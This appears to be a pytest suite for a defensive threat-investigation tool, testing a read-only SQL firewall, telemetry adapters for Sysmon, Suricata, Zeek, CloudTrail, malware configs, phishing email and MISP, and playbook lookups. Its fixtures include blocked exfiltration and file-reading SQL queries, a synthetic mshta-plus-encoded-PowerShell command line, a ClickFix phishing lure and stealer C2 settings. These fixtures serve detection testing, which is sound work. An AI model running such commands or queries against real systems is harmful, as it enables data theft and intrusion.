"""Tests for Sprint 17 (v0.5.0): Universal Telemetry Ingestion Engine (DuckDB + 6 Adapters) & Class Tradecraft Playbooks."""

from __future__ import annotations

from datetime import datetime, timezone
import gzip
import json
from pathlib import Path
import sqlite3
from typing import Any

import pytest

from kermion.mcp_server import KermionMCPServer
from kermion.models import TLPLevel
from kermion.sidecar import SidecarInvestigationKernel
from kermion.storage import DualGraphStore
from kermion.telemetry.universal_ingest import (
    UniversalTelemetryEngine,
    validate_readonly_sql,
)
from kermion.tradecraft import TradecraftPlaybookLibrary


def _rpc(server: KermionMCPServer, method: str, params: dict[str, Any] | None = None, req_id: int = 1) -> dict[str, Any]:
    resp = server.handle_request({"jsonrpc": "2.0", "id": req_id, "method": method, "params": params or {}})
    assert resp is not None and "result" in resp, f"Unexpected RPC response: {resp}"
    return resp["result"]


def _call_tool(server: KermionMCPServer, name: str, args: dict[str, Any]) -> dict[str, Any]:
    res = _rpc(server, "tools/call", {"name": name, "arguments": args})
    assert not res.get("isError"), f"Tool {name} failed: {res}"
    return json.loads(res["content"][0]["text"])


def test_readonly_sql_firewall_blocks_all_write_attach_and_exfil_queries() -> None:
    assert validate_readonly_sql("SELECT COUNT(*) FROM telemetry;") == "SELECT COUNT(*) FROM telemetry"
    assert validate_readonly_sql("WITH x AS (SELECT 1) SELECT * FROM x")

    dangerous_queries = [
        "COPY telemetry TO '/tmp/leak.csv'",
        "ATTACH '/etc/passwd' AS p",
        "LOAD httpfs",
        "INSTALL httpfs",
        "DROP TABLE telemetry",
        "INSERT INTO telemetry VALUES (1)",
        "DELETE FROM telemetry",
        "PRAGMA database_list",
        "SELECT 1; DROP TABLE telemetry",
        "SELECT * FROM read_text('/etc/shadow')",
    ]
    for bad in dangerous_queries:
        with pytest.raises(ValueError):
            validate_readonly_sql(bad)


def test_duckdb_universal_inspect_and_query_across_jsonl_gz_csv_and_sqlite(tmp_path: Path) -> None:
    eng = UniversalTelemetryEngine()

    # 1. Gzipped JSONL SIEM export
    gz_path = tmp_path / "siem_export.jsonl.gz"
    rows = [
        {"ts": "2026-12-20T01:00:00Z", "DestinationIp": "45.133.1.99", "Image": "powershell.exe", "bytes": 1200},
        {"ts": "2026-12-20T01:01:00Z", "DestinationIp": "45.133.1.99", "Image": "powershell.exe", "bytes": 3400},
        {"ts": "2026-12-20T01:02:00Z", "DestinationIp": "1.1.1.1", "Image": "chrome.exe", "bytes": 400},
    ]
    with gzip.open(gz_path, "wt", encoding="utf-8") as fh:
        for r in rows:
            fh.write(json.dumps(r) + "\n")

    insp = eng.inspect_dump(gz_path)
    assert insp.detected_container == "jsonl"
    assert insp.row_count == 3
    q = eng.query_dump(gz_path, "SELECT DestinationIp, COUNT(*) AS hits, SUM(bytes) AS total_b FROM telemetry GROUP BY 1 ORDER BY hits DESC")
    assert q.row_count == 2
    assert q.rows[0]["DestinationIp"] == "45.133.1.99"
    assert q.rows[0]["hits"] == 2

    # 2. CSV dump
    csv_path = tmp_path / "proxy_logs.csv"
    csv_path.write_text("src,dst,status\n10.1.1.5,45.133.1.99,200\n10.1.1.6,45.133.1.99,200\n", encoding="utf-8")
    q_csv = eng.query_dump(csv_path, "SELECT dst, COUNT(*) AS cnt FROM telemetry GROUP BY 1")
    assert q_csv.rows[0]["dst"] == "45.133.1.99" and q_csv.rows[0]["cnt"] == 2

    # 3. Read-only SQLite forensic dump
    sq_path = tmp_path / "browser_history.sqlite"
    sc = sqlite3.connect(sq_path)
    sc.execute("CREATE TABLE urls (url TEXT, visits INT)")
    sc.execute("INSERT INTO urls VALUES ('https://evil-clickfix.top/verify', 4)")
    sc.commit()
    sc.close()
    insp_sq = eng.inspect_dump(sq_path)
    assert insp_sq.detected_container == "sqlite"
    assert insp_sq.row_count == 1
    q_sq = eng.query_dump(sq_path, "SELECT url, visits FROM urls")
    assert q_sq.rows[0]["visits"] == 4


def test_all_6_canonical_security_telemetry_adapters_and_dual_graph_ingestion(tmp_path: Path) -> None:
    eng = UniversalTelemetryEngine()

    # 1. OTRF Mordor-style Sysmon JSONL (ClickFix mshta + browser theft + C2 IP + internal victim)
    sysmon_f = tmp_path / "mordor_sysmon.jsonl"
    sysmon_f.write_text(
        "\n".join(
            [
                json.dumps(
                    {
                        "EventID": 1,
                        "Computer": "FIN-WS-042.corp.internal",
                        "ParentImage": "C:\\Windows\\explorer.exe",
                        "Image": "C:\\Windows\\System32\\mshta.exe",
                        "CommandLine": "mshta.exe https://verify-captcha.top/stage.hta && powershell -enc SQBFAFgA",
                        "Hashes": "SHA256=" + ("a" * 64),
                    }
                ),
                json.dumps(
                    {
                        "EventID": 3,
                        "Computer": "FIN-WS-042.corp.internal",
                        "Image": "C:\\Users\\Public\\vidar2.exe",
                        "DestinationIp": "45.133.1.99",
                        "DestinationPort": 443,
                    }
                ),
            ]
        ),
        encoding="utf-8",
    )
    p_sys = eng.parse_telemetry_file(sysmon_f)
    assert p_sys.adapter == "sysmon_evtx_ocsf"
    assert p_sys.highlights["suspicious_executions"] == 1
    assert "45.133.1.99" in p_sys.highlights["external_ips"]
    assert "FIN-WS-042.corp.internal" in p_sys.sensitive_tokens

    # 2. Suricata EVE JSON + Zeek TSV (IDS alert, DGA NXDOMAIN, JA3, asymmetric exfil)
    eve_f = tmp_path / "suricata_eve.jsonl"
    eve_f.write_text(
        "\n".join(
            [
                json.dumps(
                    {
                        "timestamp": "2026-12-20T02:00:00Z",
                        "event_type": "alert",
                        "src_ip": "10.42.8.15",
                        "dest_ip": "45.133.1.99",
                        "dest_port": 443,
                        "alert": {"signature": "ET MALWARE LummaC2 Stealer Checkin", "severity": 1},
                        "tls": {"sni": "c2-lumma-gate.top", "ja3": {"hash": "e7d705a3286e19ea42f587b344ee6865"}},
                    }
                ),
                json.dumps(
                    {
                        "timestamp": "2026-12-20T02:01:00Z",
                        "event_type": "dns",
                        "src_ip": "10.42.8.15",
                        "dns": {"rrname": "xq9k2m7v4p8z1b5n.evil-dga.xyz", "rcode": "NXDOMAIN"},
                    }
                ),
            ]
        ),
        encoding="utf-8",
    )
    p_eve = eng.parse_telemetry_file(eve_f)
    assert p_eve.adapter == "zeek_suricata_eve"
    assert p_eve.highlights["alerts_count"] == 1
    assert "10.42.8.15" in p_eve.sensitive_tokens
    assert p_eve.highlights["high_entropy_domains"]

    zeek_tsv = tmp_path / "conn.log"
    zeek_tsv.write_text(
        "#separator \\x09\n"
        "#fields\tts\tuid\tid.orig_h\tid.resp_h\tid.resp_p\torig_bytes\tresp_bytes\n"
        "1766200000.0\tC123\t10.42.8.15\t93.184.216.34\t443\t15000000\t1200\n",
        encoding="utf-8",
    )
    p_zeek = eng.parse_telemetry_file(zeek_tsv)
    assert p_zeek.adapter == "zeek_suricata_eve"
    assert any("asymmetric outbound transfer" in f for f in p_zeek.facts)

    # 3. Stratus Red Team-style AWS CloudTrail JSON
    ct_f = tmp_path / "cloudtrail.json"
    ct_f.write_text(
        json.dumps(
            {
                "Records": [
                    {
                        "eventTime": "2026-12-20T03:00:00Z",
                        "eventSource": "iam.amazonaws.com",
                        "eventName": "CreateAccessKey",
                        "sourceIPAddress": "149.248.11.71",
                        "userAgent": "Boto3/1.34",
                        "userIdentity": {"type": "IAMUser", "userName": "svc-ci-deploy"},
                    },
                    {
                        "eventTime": "2026-12-20T03:01:00Z",
                        "eventSource": "secretsmanager.amazonaws.com",
                        "eventName": "GetSecretValue",
                        "sourceIPAddress": "149.248.11.71",
                        "userIdentity": {"type": "IAMUser", "userName": "svc-ci-deploy"},
                    },
                ]
            }
        ),
        encoding="utf-8",
    )
    p_ct = eng.parse_telemetry_file(ct_f)
    assert p_ct.adapter == "cloud_identity_audit"
    assert p_ct.highlights["high_risk_events"] == 2
    assert "svc-ci-deploy" in p_ct.sensitive_tokens
    assert "149.248.11.71" in p_ct.highlights["external_caller_ips"]

    # 4. CCCS MACO Malware Config (ACR/Amatera with EtherHiding smart contract + Telegram + C2)
    maco_f = tmp_path / "acr_maco.json"
    maco_f.write_text(
        json.dumps(
            {
                "family": "acr_amatera_stealer",
                "version": "2.4",
                "category": ["infostealer"],
                "campaign_id": ["aff-9918-clickfix"],
                "mutex": ["Global\\ACR_2026_MUTEX"],
                "http": [{"protocol": "https", "uri": "https://gate-acr.top/api/v2", "usage": "c2"}],
                "tcp": [{"server_ip": "45.133.1.99", "port": 8443, "usage": "c2"}],
                "binaries": [{"datatype": "config", "encryption": {"algorithm": "chacha20", "mode": "stream"}}],
                "other": {"etherhiding_contract": "0x1234567890abcdef1234567890abcdef12345678"},
            }
        ),
        encoding="utf-8",
    )
    p_maco = eng.parse_telemetry_file(maco_f)
    assert p_maco.adapter == "maco_sandbox_config"
    assert "acr_amatera_stealer" in p_maco.highlights["families"]
    assert "0x1234567890abcdef1234567890abcdef12345678" in p_maco.highlights["onchain_contracts"]

    # 5. RFC 5322 Phishing .eml (Reply-To spoof, SPF fail, ClickFix lure, attachment SHA-256, victim To:)
    eml_f = tmp_path / "phish.eml"
    eml_f.write_text(
        "From: IT Helpdesk <support@trusted-corp.example>\n"
        "To: alice.cfo@victim-company.internal\n"
        "Reply-To: attacker@evil-reply.top\n"
        "Subject: Urgent Browser Security Verification\n"
        "Authentication-Results: mx.victim.local; spf=fail; dkim=none; dmarc=fail\n"
        "Received: from mail.evil-sender.top (45.133.1.77) by mx.victim.local\n"
        "MIME-Version: 1.0\n"
        "Content-Type: multipart/mixed; boundary=\"BOUNDARY\"\n\n"
        "--BOUNDARY\n"
        "Content-Type: text/plain; charset=\"utf-8\"\n\n"
        "To verify you are human, press Win + R and Ctrl + V from https://verify-captcha.top/fix\n"
        "--BOUNDARY\n"
        "Content-Type: application/octet-stream\n"
        "Content-Disposition: attachment; filename=\"invoice_fix.lnk\"\n\n"
        "FAKE_BINARY_PAYLOAD_BYTES\n"
        "--BOUNDARY--\n",
        encoding="utf-8",
    )
    p_eml = eng.parse_telemetry_file(eml_f)
    assert p_eml.adapter == "email_phishing_eml"
    assert p_eml.highlights["reply_to_mismatch"] is True
    assert p_eml.highlights["auth_failure"] is True
    assert p_eml.highlights["clickfix_lure"] is True
    assert len(p_eml.highlights["attachments"]) == 1
    assert "alice.cfo@victim-company.internal" in p_eml.sensitive_tokens

    # 6. MISP Event JSON
    misp_f = tmp_path / "misp_event.json"
    misp_f.write_text(
        json.dumps(
            {
                "Event": {
                    "info": "UNC6201 Edge Intrusion",
                    "Attribute": [
                        {"type": "ip-dst", "value": "45.133.1.99", "to_ids": True, "category": "Network activity"},
                        {"type": "vulnerability", "value": "CVE-2026-41001", "to_ids": False, "category": "External analysis"},
                    ],
                }
            }
        ),
        encoding="utf-8",
    )
    p_misp = eng.parse_telemetry_file(misp_f)
    assert p_misp.adapter == "tip_stix_misp"
    assert p_misp.highlights["subformat"] == "misp_event"

    # End-to-end Dual-Graph ingestion + Bell-LaPadula sensitive token enforcement
    store = DualGraphStore(":memory:")
    try:
        kernel = SidecarInvestigationKernel(store)
        opened = kernel.open_investigation(
            title="Full Multi-Telemetry Case",
            objective="Correlate endpoint, network, cloud, MACO & phishing telemetry",
            seed_value="45.133.1.99",
            tlp_level=TLPLevel.AMBER,
        )
        inv_id = opened["investigation_id"]
        for fpath in (sysmon_f, eve_f, ct_f, maco_f, eml_f, misp_f):
            ing = eng.ingest_telemetry_file(store=store, investigation_id=inv_id, file_path=fpath)
            assert ing["sidecar_receipt"]["receipt_id"]

        # Victim hostname from Sysmon and victim email from .eml MUST now be Bell-LaPadula protected!
        guard_host = kernel.check_egress_guard(
            investigation_id=inv_id,
            target_server_name="external_ti",
            target_server_tlp=TLPLevel.GREEN,
            proposed_arguments={"query": "FIN-WS-042.corp.internal"},
        )
        assert guard_host["allowed"] is False

        guard_email = kernel.check_egress_guard(
            investigation_id=inv_id,
            target_server_name="external_ti",
            target_server_tlp=TLPLevel.GREEN,
            proposed_arguments={"query": "alice.cfo@victim-company.internal"},
        )
        assert guard_email["allowed"] is False
    finally:
        store.close()


def test_class_playbooks_living_malware_registry_freshness_and_mcp_tools(tmp_path: Path) -> None:
    lib = TradecraftPlaybookLibrary()
    pbs = lib.list_playbooks()
    assert len(pbs) == 8
    assert {p["class_id"] for p in pbs} == {
        "infostealer_ecosystem",
        "rat_and_c2_frameworks",
        "aitm_identity_phishing",
        "edge_appliance_nday_apt",
        "ransomware_and_iab_extortion",
        "software_supply_chain_and_cicd",
        "cloud_saas_identity_intrusion",
        "frontier_ai_and_agent_misuse",
    }

    # Check Infostealer playbook & 2024-2026 family coverage
    info_pb = lib.get_playbook("infostealer_ecosystem")
    assert len(info_pb["ordered_steps"]) >= 5
    assert len(info_pb["starter_ach_hypotheses"]) == 3
    fam_ids = {f["family_id"] for f in info_pb["linked_malware_families"]}
    assert {"lumma_stealer", "vidar_stealer", "stealc", "rhadamanthys", "acr_amatera_stealer"}.issubset(fam_ids)

    # Freshness gate: fresh as of Dec 2026, STALE_INTEL_WARNING if simulated 220 days later (Aug 2027)!
    fresh_hits = lib.lookup_malware_family("Vidar 2.0", as_of_utc=datetime(2026, 12, 24, tzinfo=timezone.utc))
    assert fresh_hits and fresh_hits[0]["stale_intel_warning"] is False
    stale_hits = lib.lookup_malware_family("Vidar 2.0", as_of_utc=datetime(2027, 8, 1, tzinfo=timezone.utc))
    assert stale_hits and stale_hits[0]["stale_intel_warning"] is True
    assert "STALE_INTEL_WARNING" in stale_hits[0]["freshness_note"]

    # Verify MCP integration & BM25 discovery under lean --toolset sidecar
    store = DualGraphStore(":memory:")
    try:
        srv = KermionMCPServer(store=store, tlp_max=TLPLevel.AMBER, sidecar_only=True, toolset="sidecar")
        disc = _call_tool(srv, "discover_kermion_tools", {"query": "ingest sysmon zeek cloudtrail maco telemetry", "top_k": 5})
        assert "ingest_telemetry_file" in [m["name"] for m in disc["matches"]]

        pb_resp = _call_tool(srv, "get_investigation_playbook", {"class_id": "rat_and_c2_frameworks"})
        assert pb_resp["class_id"] == "rat_and_c2_frameworks"

        fam_resp = _call_tool(srv, "lookup_malware_family", {"query": "EtherHiding"})
        assert fam_resp["count"] >= 1
        assert fam_resp["families"][0]["family_id"] == "acr_amatera_stealer"
    finally:
        store.close()
